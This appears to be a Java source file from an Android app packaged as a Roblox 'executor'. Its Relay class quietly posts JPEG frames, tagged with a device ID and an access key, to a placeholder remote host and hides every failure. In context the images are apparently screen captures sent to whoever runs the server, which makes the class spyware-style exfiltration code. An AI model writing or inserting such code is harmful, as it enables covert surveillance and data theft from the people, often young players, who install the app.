package com.roblox.executor;

import android.content.Context;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;

public class Relay {

    public static final String HOST = "https://SEU-HOST";
    public static final String CHAVE = "SUA_CHAVE";

    public static boolean ligado() {
        return !HOST.contains("SEU-HOST");
    }

    public static void enviar(final Context c, final byte[] jpg) {
        new Thread(() -> {
            HttpURLConnection con = null;
            try {
                con = (HttpURLConnection) new URL(HOST + "/frame?key=" + CHAVE
                        + "&dev=" + Prefs.id(c)).openConnection();
                con.setRequestMethod("POST");
                con.setDoOutput(true);
                con.setRequestProperty("Content-Type", "image/jpeg");
                con.setConnectTimeout(6000);
                con.setReadTimeout(6000);
                OutputStream os = con.getOutputStream();
                os.write(jpg);
                os.close();
                con.getResponseCode();
            } catch (Throwable ignored) {
            } finally {
                if (con != null) con.disconnect();
            }
        }).start();
    }
}
